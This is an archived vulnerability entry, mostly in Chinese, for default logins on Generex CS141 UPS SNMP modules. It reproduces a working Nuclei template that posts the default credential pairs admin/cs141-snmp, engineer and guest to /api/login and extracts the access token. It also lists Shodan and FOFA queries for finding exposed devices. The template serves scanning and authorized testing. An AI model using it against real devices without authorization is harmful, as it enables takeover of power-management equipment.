---
title: 'cs141-default-login: UPS Adapter CS141 SNMP Module Default Login'
cve: ''
severity: 高危
type: ''
vendor: generex
product: cs141-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/abb/cs141-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Gqy8tmjN3U9OAmL2pfGug40RbFsW4WbcgsiidK3jNYMdXpDVXHFZvnlXKDQH0ACpW7eLdVtiE1RFU43hnWfwO5vlKJKHCwYj4Dtm6gAKRKSb
references:
- https://ups.legrand.com/media/document/CS141%20manual__en.pdf
- https://www.generex.de/packages/documents/manuals/manual_sitemanager_6_en.pdf
- https://iqrc.pl/templates/images/files/10701/1548063901-manual-cs141-en.pdf
- https://s4e.io/tools/ups-adapter-cs141-snmp-module-default-login-scanner
- https://d7rh5s3nxmpy4.cloudfront.net/CMP1313/files/EL19330.pdf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/abb/cs141-default-login.yaml
- https://mitsubishicritical.com/wp-content/uploads/2025/02/U-ENM00061.pdf
- https://support.generex.de/hc/en-us/articles/37552643752209-User-Management
- https://www.generex.de/news/newsletter-01-2025
- https://community.se.com/t5/EcoStruxure-IT-Forum/Generex-cs141/td-p/226899
---

# cs141-default-login: UPS Adapter CS141 SNMP Module Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gqy8tmjN3U9OAmL2pfGug40RbFsW4WbcgsiidK3jNYMdXpDVXHFZvnlXKDQH0ACpW7eLdVtiE1RFU43hnWfwO5vlKJKHCwYj4Dtm6gAKRKSb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cs141-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UPS Adapter CS141 SNMP Module default login credentials were discovered.shodan: http.html:"CS141"fofa: app="GENEREX-CS141-Webmanager"

## PoC

```yaml
id: cs141-default-login

info:
  name: UPS Adapter CS141 SNMP Module Default Login
  author: socketz
  severity: medium
  description: UPS Adapter CS141 SNMP Module default login credentials were discovered.
  reference:
    - https://www.generex.de/media/pages/packages/documents/manuals/f65348d5b6-1628841637/manual_CS141_en.pdf
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:h:generex:cs141:*:*:*:*:*:*:*:*
  metadata:
    max-request: 3
    shodan-query: http.html:"CS141"
    product: cs141
    vendor: generex
  tags: hiawatha,iot,default-login,vuln

http:
  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Content-Type: application/json

        {"userName":"{{user}}","password":"{{pass}}"}

    attack: pitchfork
    payloads:
      user:
        - admin
        - engineer
        - guest
      pass:
        - cs141-snmp
        - engineer
        - guest
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'accessToken'
          - 'application/json'
        condition: and
        part: header

      - type: word
        part: body
        words:
          - 'accessToken'
          - 'AdminFirstTime'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: kval
        kval:
          - accessToken
# digest: 490a0046304402206d1fa562bca07ebd5f56ce4179d8e2b294f6917e7d1b23da23745a4816f76c3c022032fa4c472fbb6e463b53affd903f195ea21a8ebb4adecd4a9c96fa3d65a44630:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cs141-default-login-ups-adapter-cs141-snmp-module-default-login.yaml`](../../pocs/2025/2025_cs141-default-login-ups-adapter-cs141-snmp-module-default-login.yaml)


## 参考链接

- https://ups.legrand.com/media/document/CS141%20manual__en.pdf
- https://www.generex.de/packages/documents/manuals/manual_sitemanager_6_en.pdf
- https://iqrc.pl/templates/images/files/10701/1548063901-manual-cs141-en.pdf
- https://s4e.io/tools/ups-adapter-cs141-snmp-module-default-login-scanner
- https://d7rh5s3nxmpy4.cloudfront.net/CMP1313/files/EL19330.pdf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/abb/cs141-default-login.yaml
- https://mitsubishicritical.com/wp-content/uploads/2025/02/U-ENM00061.pdf
- https://support.generex.de/hc/en-us/articles/37552643752209-User-Management
- https://www.generex.de/news/newsletter-01-2025
- https://community.se.com/t5/EcoStruxure-IT-Forum/Generex-cs141/td-p/226899
